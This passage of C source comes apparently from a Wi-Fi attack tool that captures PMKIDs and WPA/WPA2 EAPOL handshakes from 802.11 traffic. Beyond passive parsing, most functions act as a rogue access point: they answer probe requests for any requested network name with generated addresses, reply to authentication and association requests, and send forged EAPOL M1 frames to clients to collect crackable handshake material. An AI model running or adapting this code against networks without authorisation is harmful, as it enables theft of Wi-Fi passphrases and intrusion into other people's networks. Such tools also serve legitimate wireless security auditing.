		pmkid = (ieee80211_pmkid_t*)wpakey->data;
		if(__hcx16be(wpakey->wpadatalen) >= IEEE80211_PMKID_SIZE)
			{
			if(pmkid->tag == TAG_VENDOR)
				{
				if(pmkid->len >= IEEE80211_PMKIDIE_SIZE)
					{
					if(memcmp(pmkid->pmkoui, rsnpmkid, SUITE_SIZE) == 0)
						{
						if(memcmp(&zeroed, pmkid->pmkid, PMKID_MAX) != 0)
							{
							(bssidl + i)->bd->status |= STAT_PMKID;
							if(memcmp((bssidl + i)->bd->pmkid, pmkid->pmkid, PMKID_MAX) == 0) return;
							memcpy((bssidl + i)->bd->pmkid, pmkid->pmkid, PMKID_MAX);
							}
						}
					}
				}
			}
		if((rdsflag == true) && ((bssidl + i)->bd->status >= STAT_PMKID)) fprintf(stdout, "PMKID|%02x%02x%02x%02x%02x%02x|%02x%02x%02x%02x%02x%02x\n",
				macfrx->addr1[0], macfrx->addr1[1], macfrx->addr1[2], macfrx->addr1[3], macfrx->addr1[4], macfrx->addr1[5],
				macfrx->addr3[0], macfrx->addr3[1], macfrx->addr3[2], macfrx->addr3[3], macfrx->addr3[4], macfrx->addr3[5]);
		}
	return;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) int get_keyinfo(u16 kyif)
{
if(kyif & WPA_KEY_INFO_ACK)
	{
	if(kyif & WPA_KEY_INFO_INSTALL) return 3; /* handshake 3 */
	else return 1; /* handshake 1 */
	}
else
	{
	if(kyif & WPA_KEY_INFO_SECURE) return 4; /* handshake 4 */
	else return 2; /* handshake 2 */
	}
return 0;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211eapol(void)
{
eapolplptr = eapauthplptr + IEEE80211_EAPAUTH_SIZE;
eapolpllen = eapauthpllen - IEEE80211_EAPAUTH_SIZE;
if((eapolpllen + IEEE80211_EAPAUTH_SIZE + IEEE80211_LLC_SIZE) > payloadlen) return;
holdfrequencyflag = true;
wpakey = (ieee80211_wpakey_t*)eapolplptr;
if((kdv = __hcx16be(wpakey->keyinfo) & WPA_KEY_INFO_TYPE_MASK) == 0)
	{
	writeepb();
	return;
	}
keyinfo = (get_keyinfo(__hcx16be(wpakey->keyinfo)));
switch(keyinfo)
	{
	case M1:
	process80211eapol_m1();
	break;

	case M2:
	if(replaycountrg == __hcx64be(wpakey->replaycount)) process80211eapol_m2rg();
	else process80211eapol_m2();
	break;

	case M3:
	process80211eapol_m3();
	break;

	case M4:
	process80211eapol_m4();
	break;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211eapauthentication(void)
{
holdfrequencyflag = true;
eapauthplptr = payloadptr + IEEE80211_LLC_SIZE;
eapauthpllen = payloadlen - IEEE80211_LLC_SIZE;
eapauth = (ieee80211_eapauth_t*)eapauthplptr;
eapauthlen = __hcx16be(eapauth->len);
if(eapauthlen > (eapauthpllen - IEEE80211_EAPAUTH_SIZE)) return;
if(eapauth->type == EAPOL_KEY) process80211eapol();
else if(eapauth->type == EAP_PACKET) writeepb();
else if(eapauth->type > EAPOL_KEY) writeepb();
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) u16 get_tags_security_rsn_ap(int infolen, u8 *infostart)
{
static size_t i;
static ieee80211_ietag_t *infoptr;
static ieee80211_rsnsectag_t *rsnsecptr;
static ieee80211_suite_t *suitelistptr;
static int rsnlen;
static u16 retsuits;
static u8 *suiteptr;

retsuits = 0;
while(0 < infolen)
	{
	infoptr = (ieee80211_ietag_t*)infostart;
	if(infolen < (int)(infoptr->len + IEEE80211_IETAG_SIZE)) return 0;
	else if(infoptr->id == TAG_RSN)
		{
		if(infoptr->len >= RSNLEN_MIN)
			{
			rsnsecptr = (ieee80211_rsnsectag_t*)infoptr->ie;
			if(__hcx16le(rsnsecptr->version) != RSN1) return 0;
			if(memcmp(rsnsecptr->gcs, rsnccmp, SUITE_SIZE) == 0) retsuits |= RSN_GCS_CCMP;
			else if(memcmp(rsnsecptr->gcs, rsntkip, SUITE_SIZE) == 0) retsuits |= RSN_GCS_TKIP;
			suitelistptr = (ieee80211_suite_t*)(infoptr->ie + IEEE80211_RSNSEC_SIZE);
			suiteptr = (u8*)suitelistptr->suite;
			rsnlen = (int)infoptr->len - IEEE80211_RSNSEC_SIZE -SUITE_SIZE;
			if(rsnlen < 0) return retsuits;
			for(i = 0; i < __hcx16le(suitelistptr->count); i ++)
				{
				if(memcmp(suiteptr, rsnccmp, SUITE_SIZE) == 0) retsuits |= RSN_PCS_CCMP;
				if(memcmp(suiteptr, rsntkip, SUITE_SIZE) == 0) retsuits |= RSN_PCS_TKIP;
				suiteptr += SUITE_SIZE;
				rsnlen -= SUITE_SIZE;
				if(rsnlen < 0) return retsuits;
				}
			suitelistptr = (ieee80211_suite_t*)suiteptr;
			suiteptr = (u8*)suitelistptr->suite;
			rsnlen -= IEEE80211_SUITE_SIZE;
			if(rsnlen < 0) return retsuits;
			for(i = 0; i < __hcx16le(suitelistptr->count); i ++)
				{
				if(memcmp(suiteptr, rsnpsk, SUITE_SIZE) == 0) retsuits |= RSN_AKM_PSK;
				else if(memcmp(suiteptr, rsnpsk256, SUITE_SIZE) == 0) retsuits |= RSN_AKM_PSK256;
				else if(memcmp(suiteptr, rsnpskft, SUITE_SIZE) == 0) retsuits |= RSN_AKM_PSKFT;
				suiteptr += SUITE_SIZE;
				rsnlen -= SUITE_SIZE;
				if(rsnlen < 0) return retsuits;
				}
			retsuits |= (suiteptr[0] & 0xc0) << 4;
			return retsuits;
			}
		}
	infostart += infoptr->len + IEEE80211_IETAG_SIZE;
	infolen -= infoptr->len + IEEE80211_IETAG_SIZE;
	}
return 0;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) u8 get_tags_security_client(int infolen, u8 *infostart)
{
static ieee80211_ietag_t *infoptr;
static ieee80211_rsnsecclienttag_t *rsnsecptr;
static ieee80211_wpasectag_t *wpasecptr;

while(0 < infolen)
	{
	infoptr = (ieee80211_ietag_t*)infostart;
	if(infolen < (int)(infoptr->len + IEEE80211_IETAG_SIZE)) return 0;
	else if(infoptr->id == TAG_RSN)
		{
		if(infoptr->len >= RSNLEN_MIN)
			{
			rsnsecptr = (ieee80211_rsnsecclienttag_t*)infoptr->ie;
			if(__hcx16le(rsnsecptr->version) != RSN1) return 0;
			if(__hcx16le(rsnsecptr->pcscount) != 1) return 0;
			if(__hcx16le(rsnsecptr->akmcount) != 1) return 0;
			if((memcmp(rsntkip, rsnsecptr->gcs, SUITE_SIZE) != 0) && (memcmp(rsnccmp, rsnsecptr->gcs, SUITE_SIZE) != 0))  return 0;
			if((memcmp(rsntkip, rsnsecptr->pcs, SUITE_SIZE) != 0) && (memcmp(rsnccmp, rsnsecptr->pcs, SUITE_SIZE) != 0))  return 0;
			if(memcmp(rsnpsk, rsnsecptr->akm, SUITE_SIZE) == 0) return 2;
			if(memcmp(rsnpsk256, rsnsecptr->akm, SUITE_SIZE) == 0) return 3;
			return 0;
			}
		}
	else if(infoptr->id == TAG_VENDOR)
		{
		if(infoptr->len >= WPALEN_MIN)
			{
			wpasecptr = (ieee80211_wpasectag_t*)infoptr->ie;
			if(memcmp(wpatype, wpasecptr->ouitype, SUITE_SIZE) != 0) return 0;
			if(__hcx16le(wpasecptr->version) != 1) return 0;
			if(__hcx16le(wpasecptr->ucscount) != 1) return 0;
			if(__hcx16le(wpasecptr->akmcount) != 1) return 0;
			if((memcmp(wpatkip, wpasecptr->mcs, SUITE_SIZE) != 0) && (memcmp(wpaccmp, wpasecptr->mcs, SUITE_SIZE) != 0))  return 0;
			if((memcmp(wpatkip, wpasecptr->ucs, SUITE_SIZE) != 0) && (memcmp(wpaccmp, wpasecptr->ucs, SUITE_SIZE) != 0))  return 0;
			if(memcmp(wpapsk, wpasecptr->akm, SUITE_SIZE) != 0) return 0;
			return 1;
			}
		}
	infostart += infoptr->len + IEEE80211_IETAG_SIZE;
	infolen -= infoptr->len + IEEE80211_IETAG_SIZE;
	}
return 0;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211disassociation(void)
{
static size_t i;
static u8 *mcl;

holdfrequencyflag = true;
if(memcmp(macfrx->addr2, macfrx->addr3, ETH_ALEN) == 0) mcl = macfrx->addr1;
else mcl = macfrx->addr2;
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) break;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, mcl, ETH_ALEN);
	if(macfrx->prot == 1) (bssidl + i)->bd->rsninfo |= RSN_MFP;
	if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
	return;
	}
if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211deauthentication(void)
{
static size_t i;
static u8 *mcl;

holdfrequencyflag = true;
if(memcmp(macfrx->addr2, macfrx->addr3, ETH_ALEN) == 0) mcl = macfrx->addr1;
else mcl = macfrx->addr2;
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) break;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, mcl, ETH_ALEN);
	if(macfrx->prot == 1) (bssidl + i)->bd->rsninfo |= RSN_MFP;
	if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
	return;
	}
if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211rts(void)
{
static size_t i;

for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr2, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr1, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211data(void)
{
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211null(void)
{
static size_t i;
static u8 *map;
static u8 *mcl;

if((macfrx->to_ds == 1) && (macfrx->from_ds == 0))
	{
	map = macfrx->addr1;
	mcl = macfrx->addr2;
	}
else if((macfrx->to_ds == 0) && (macfrx->from_ds == 1))
	{
	map = macfrx->addr2;
	mcl = macfrx->addr1;
	}
else return;
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) break;
	if(memcmp((bssidl + i)->bd->mac, map, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, mcl, ETH_ALEN);
	if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
	return;
	}
if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211backreq(void)
{
static size_t i;

for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr2, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr1, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211back(void)
{
static size_t i;

for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr2, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr1, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211trigger(void)
{
static size_t i;

for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr2, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr1, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211vht(void)
{
static size_t i;

for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr2, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr1, ETH_ALEN) == 0)
		{
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211noaction(void)
{
static size_t i;

for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
		{
		if(memcmp(macfrx->addr2, macfrx->addr3, ETH_ALEN) != 0)
			{
			(bssidl + i)->sec = tsakt.tv_sec;
			(bssidl + i)->bd->seccl = tsakt.tv_sec;
			memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
			if(macfrx->prot == 1) (bssidl + i)->bd->rsninfo |= RSN_MFP;
			if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
			return;
			}
		if(memcmp(macfrx->addr1, macfrx->addr3, ETH_ALEN) != 0)
			{
			(bssidl + i)->sec = tsakt.tv_sec;
			(bssidl + i)->bd->seccl = tsakt.tv_sec;
			memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
			if(macfrx->prot == 1) (bssidl + i)->bd->rsninfo |= RSN_MFP;
			if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
			return;
			}
		}
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211action(void)
{
static size_t i;
static ieee80211_action_t *action;
static ieee80211_ietag_t * essidtag;

if((seqaction == macfrx->sequence) && (macfrx->retry == 1)) return;
seqaction = macfrx->sequence;
if(payloadlen > (IEEE80211_ACTION_SIZE + IEEE80211_IETAG_SIZE))
	{
	action = (ieee80211_action_t*)payloadptr;
	if((action->category == RADIO_MEASUREMENT) && (action->code == NEIGHBOR_REPORT_REQUEST))
		{
		essidtag = (ieee80211_ietag_t*)action->ie;
		if((essidtag->id == TAG_SSID) && (essidtag->len > 0) && (essidtag->len < ESSID_MAX) && (essidtag->ie[0] != 0))
			{
			for(i = 0; i < ESSIDL_MAX - 1; i++)
				{
				if((essidl + i)->sec == 0) break;
				if((essidl + i)->ed->len != essidtag->len) continue;
				if(memcmp((essidl + i)->ed->essid, essidtag->ie, essidtag->len) != 0) continue;
				(essidl + i)->sec = tsakt.tv_sec;
				if(i > ESSIDL_SORT) qsort(essidl, i + 1, ESSIDL_SIZE, sort_essidl_by_sec);
				return;
				}
			(essidl + i)->sec = tsakt.tv_sec;
			memset((essidl + i)->ed, 0, ED_SIZE);
			(essidl + i)->ed->secfirst = tsakt.tv_sec;
			(essidl + i)->ed->len = essidtag->len;
			memcpy((essidl + i)->ed->essid, essidtag->ie, essidtag->len);
			qsort(essidl, i + 1, ESSIDL_SIZE, sort_essidl_by_sec);
			writeepb();
			return;
			}
		}
	}
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
		{
		if(memcmp(macfrx->addr2, macfrx->addr3, ETH_ALEN) != 0)
			{
			(bssidl + i)->sec = tsakt.tv_sec;
			(bssidl + i)->bd->seccl = tsakt.tv_sec;
			memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
			if(macfrx->prot == 1) (bssidl + i)->bd->rsninfo |= RSN_MFP;
			if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
			return;
			}
		if(memcmp(macfrx->addr1, macfrx->addr3, ETH_ALEN) != 0)
			{
			(bssidl + i)->sec = tsakt.tv_sec;
			(bssidl + i)->bd->seccl = tsakt.tv_sec;
			memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
			if(macfrx->prot == 1) (bssidl + i)->bd->rsninfo |= RSN_MFP;
			if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
			return;
			}
		}
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211reassociationresponse(void)
{
static size_t i;

for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
	if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
	return;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211associationresponse(void)
{
static size_t i;

holdfrequencyflag = true;
if(memcmp(macfrx->addr1, macclrg, ETH_ALEN) != 0) return;
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) return;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
	if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
	return;
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211reassociationrequest(void)
{
static size_t i;
static ieee80211_reassoc_req_t *reassociationrequest;
static u16 reassociationrequestlen;
static u8 akdv;

if(payloadlen < (IEEE80211_REASSOCIATIONREQUEST_SIZE + IEEE80211_IETAG_SIZE)) return;
reassociationrequestlen = payloadlen - IEEE80211_REASSOCIATIONREQUEST_SIZE;
holdfrequencyflag = true;
if((seqreassociation == macfrx->sequence) && (macfrx->retry == 1)) return;
seqreassociation = macfrx->sequence;
writeepb();
if((deauthflag == true) && (memcmp(macfrx->addr3, macaprg, 3) != 0)) return;
reassociationrequest = (ieee80211_reassoc_req_t*)payloadptr;
akdv = get_tags_security_client(reassociationrequestlen, reassociationrequest->ie);
if((akdv > 0) && (akdv <= 3)) send_reassociationresponse(macfrx->addr2, macfrx->addr3);
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) break;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
	break;
	}
qsort(bssidl, BSSIDL_MAX, BSSIDL_SIZE, sort_bssidl_by_sec);
if((akdv > 0) && (akdv <= 3))
	{
	if(akdv == 2) send_eapolm1_wpa2(macfrx->addr2, macfrx->addr3);
	else if(akdv == 1) send_eapolm1_wpa1(macfrx->addr2, macfrx->addr3);
	else if(akdv == 3) send_eapolm1_wpa2v3(macfrx->addr2, macfrx->addr3);
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211associationrequest(void)
{
static size_t i;
static ieee80211_assoc_req_t *associationrequest;
static u16 associationrequestlen;
static u8 akdv;

if(payloadlen < (IEEE80211_ASSOCIATIONREQUEST_SIZE + IEEE80211_IETAG_SIZE)) return;
associationrequestlen = payloadlen - IEEE80211_ASSOCIATIONREQUEST_SIZE;
holdfrequencyflag = true;
if((seqassociation == macfrx->sequence) && (macfrx->retry == 1)) return;
seqassociation = macfrx->sequence;
writeepb();
if((deauthflag == true) && (memcmp(macfrx->addr3, macaprg, 3) != 0)) return;
associationrequest = (ieee80211_assoc_req_t*)payloadptr;
akdv = get_tags_security_client(associationrequestlen, associationrequest->ie);
if((akdv > 0) && (akdv <= 3)) send_associationresponse(macfrx->addr2, macfrx->addr3);
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) break;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	(bssidl + i)->sec = tsakt.tv_sec;
	(bssidl + i)->bd->seccl = tsakt.tv_sec;
	memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
	break;
	}
qsort(bssidl, BSSIDL_MAX, BSSIDL_SIZE, sort_bssidl_by_sec);
if((akdv > 0) && (akdv <= 3))
	{
	if(akdv == 2) send_eapolm1_wpa2(macfrx->addr2, macfrx->addr3);
	else if(akdv == 1) send_eapolm1_wpa1(macfrx->addr2, macfrx->addr3);
	else if(akdv == 3) send_eapolm1_wpa2v3(macfrx->addr2, macfrx->addr3);
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211authentication(void)
{
static size_t i;
static ieee80211_auth_t *auth;

holdfrequencyflag = true;
if((seqauthentication == macfrx->sequence) && (macfrx->retry == 1)) return;
seqauthentication = macfrx->sequence;
if(payloadlen < IEEE80211_AUTH_SIZE) return;
auth = (ieee80211_auth_t*)payloadptr;
if(auth->algorithm > OPEN_SYSTEM) writeepb();
if(__hcx16le(auth->sequence) == 1)
	{
	if(auth->algorithm == OPEN_SYSTEM)
		{
		if(deauthflag == false) send_authenticationresponse(macfrx->addr2, macfrx->addr3);
		else if(memcmp(macfrx->addr3, macaprg, 3) == 0) send_authenticationresponse(macfrx->addr2, macfrx->addr3);
		}
	else writeepb();
	for(i = 0; i < BSSIDL_MAX - 1; i++)
		{
		if((bssidl + i)->sec == 0) break;
		if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr2, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
	}
else if(__hcx16le(auth->sequence) == 2)
	{
	for(i = 0; i < BSSIDL_MAX - 1; i++)
		{
		if((bssidl + i)->sec == 0) break;
		if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
		if(deauthflag == false)
			{
			if(((bssidl + i)->bd->status & STAT_M1) == 0)
				{
				if(memcmp(macfrx->addr1, macclrg, ETH_ALEN) == 0)
					{
					if(((bssidl + i)->bd->len != 0) && ((bssidl + i)->bd->essid[0] != 0)) send_associationrequest((bssidl + i)->bd);
					return;
					}
				}
			}
		(bssidl + i)->sec = tsakt.tv_sec;
		(bssidl + i)->bd->seccl = tsakt.tv_sec;
		memcpy((bssidl + i)->bd->maccl, macfrx->addr1, ETH_ALEN);
		if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
		return;
		}
	if(i > BSSIDL_SORT) qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
	}
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211proberequest(void)
{
static size_t i;
static ieee80211_proberequest_t *proberequest;
static ieee80211_ietag_t * essidtag;

if(payloadlen < (IEEE80211_PROBEREQUEST_SIZE + IEEE80211_IETAG_SIZE)) return;
proberequest = (ieee80211_proberequest_t*)payloadptr;
essidtag = (ieee80211_ietag_t*)proberequest->ie;
if((essidtag->id != TAG_SSID) || (essidtag->len == 0) || (essidtag->len > ESSID_MAX) || (essidtag->ie[0] == 0))
	{
	send_proberesponse(macfrx->addr2, essidl->ed->mac, essidl->ed->len, essidl->ed->essid);
	return;
	}
for(i = 0; i < ESSIDL_MAX - 1; i++)
	{
	if((essidl + i)->sec == 0) break;
	if((essidl + i)->ed->len != essidtag->len) continue;
	if(memcmp((essidl + i)->ed->essid, essidtag->ie, essidtag->len) != 0) continue;
	(essidl + i)->sec = tsakt.tv_sec;
	if(deauthflag == false)
		{
		if((memcmp(macfrx->addr1, macbc, ETH_ALEN) != 0) && (memcmp(macfrx->addr1, zeroed, ETH_ALEN) != 0)) memcpy((essidl + i)->ed->mac, macfrx->addr1, ETH_ALEN);
		}
	send_proberesponse(macfrx->addr2, (essidl + i)->ed->mac, (essidl + i)->ed->len, (essidl + i)->ed->essid);
	if(i > ESSIDL_SORT) qsort(essidl, i + 1, ESSIDL_SIZE, sort_essidl_by_sec);
	return;
	}
(essidl + i)->sec = tsakt.tv_sec;
memset((essidl + i)->ed, 0, ED_SIZE);
(essidl + i)->ed->secfirst = tsakt.tv_sec;
(essidl + i)->ed->len = essidtag->len;
memcpy((essidl + i)->ed->essid, essidtag->ie, essidtag->len);
(essidl + i)->ed->mac[5] = nicaprg & 0xff;
(essidl + i)->ed->mac[4] = (nicaprg >> 8) & 0xff;
(essidl + i)->ed->mac[3] = (nicaprg >> 16) & 0xff;
(essidl + i)->ed->mac[2] = ouiaprg & 0xff;
(essidl + i)->ed->mac[1] = (ouiaprg >> 8) & 0xff;
(essidl + i)->ed->mac[0] = (ouiaprg >> 16) & 0xff;
nicaprg++;
if(deauthflag == false)
	{
	if((memcmp(macfrx->addr1, macbc, ETH_ALEN) != 0) && (memcmp(macfrx->addr1, zeroed, ETH_ALEN) != 0)) memcpy((essidl + i)->ed->mac, macfrx->addr1, ETH_ALEN);
	}
send_proberesponse(macfrx->addr2, (essidl + i)->ed->mac, (essidl + i)->ed->len, (essidl + i)->ed->essid);
